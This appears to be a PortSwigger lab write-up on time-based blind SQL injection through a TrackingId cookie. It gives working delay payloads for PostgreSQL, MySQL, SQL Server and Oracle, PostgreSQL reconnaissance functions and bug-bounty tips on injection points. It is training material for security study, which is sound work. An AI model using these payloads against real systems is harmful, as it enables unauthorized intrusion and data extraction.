# Blind SQL Injection with Time Delays (PostgreSQL)

## Lab Goal

Exploit a **Blind SQL Injection vulnerability** in the tracking cookie to cause a **10-second delay** in the application's response.

---

# Vulnerability

The application uses a **TrackingId cookie** for analytics.

Example:

```http
Cookie: TrackingId=xyz
```

The value of the cookie is inserted into a SQL query without proper sanitization.

The application does not return database results or errors, so the only observable behavior is the **response time**.

---

# Detection

Testing SQL Injection in the TrackingId cookie:

```sql
'
```

did not show any visible difference because this is a **Blind SQL Injection** vulnerability.

The application does not reveal:

- SQL errors
- Query results
- Different responses

Instead, we use **time delays** as an information channel.

---

# Identifying the Database Type

Different database systems have different delay functions.

## PostgreSQL

Uses:

```sql
pg_sleep()
```

Payload:

```sql
'||pg_sleep(5)--
```

---

## MySQL

Uses:

```sql
SLEEP()
```

Example:

```sql
' OR SLEEP(5)#
```

---

## SQL Server

Uses:

```sql
WAITFOR DELAY
```

Example:

```sql
'; WAITFOR DELAY '0:0:5'--
```

---

## Oracle

Uses:

```sql
DBMS_PIPE.RECEIVE_MESSAGE()
```

Example:

```sql
'||(SELECT DBMS_PIPE.RECEIVE_MESSAGE('a',5) FROM dual)||'
```

---

# Exploitation

Testing PostgreSQL payload:

```sql
'||pg_sleep(5)--
```

The response was delayed by approximately 5 seconds.

This confirmed:

```
Database = PostgreSQL
```

and that the SQL Injection vulnerability is exploitable.

---

# Solving the Lab

The lab requires causing:

```
10 second delay
```

Therefore, increase the sleep duration:

Payload:

```sql
'||pg_sleep(10)--
```

The server response was delayed by 10 seconds, solving the lab.

---

# Why It Works

The backend query is vulnerable because user input is directly inserted into SQL.

The injected payload:

```sql
'||pg_sleep(10)--
```

breaks out of the original SQL string and executes:

```sql
pg_sleep(10)
```

PostgreSQL pauses execution for 10 seconds before returning the response.

The delay proves that:

- SQL Injection exists.
- The database executes attacker-controlled SQL.

---

# Blind SQL Injection Types

| Type | Information Channel |
|---|---|
| Boolean-Based Blind SQLi | True/False response difference |
| Conditional Error SQLi | Database errors |
| Time-Based Blind SQLi | Response delay |
| Out-of-Band SQLi | External interaction |

---

# PostgreSQL Useful Functions

## Delay

```sql
pg_sleep(seconds)
```

Example:

```sql
pg_sleep(10)
```

---

## Database Version

```sql
version()
```

---

## Current Database

```sql
current_database()
```

---

## Current User

```sql
current_user
```

---

# Bug Bounty Notes

Time-Based SQL Injection is useful when:

- No SQL errors are displayed.
- No query results are reflected.
- Response content is always identical.

Look for injection points in:

```
Cookies

Headers

Parameters

JSON fields

API requests
```

Common delay functions:

### PostgreSQL

```sql
pg_sleep()
```

### MySQL

```sql
SLEEP()
```

### SQL Server

```sql
WAITFOR DELAY
```

### Oracle

```sql
DBMS_PIPE.RECEIVE_MESSAGE()
```

---

# Payload Used

PostgreSQL delay test:

```sql
'||pg_sleep(5)--
```

Final solution:

```sql
'||pg_sleep(10)--
```

---

# PortSwigger Lab

**Category:** Blind SQL Injection

**Technique:** Time-Based Blind SQL Injection

**Database:** PostgreSQL

**Injection Point:** TrackingId Cookie

**Lab:** Blind SQL injection with time delays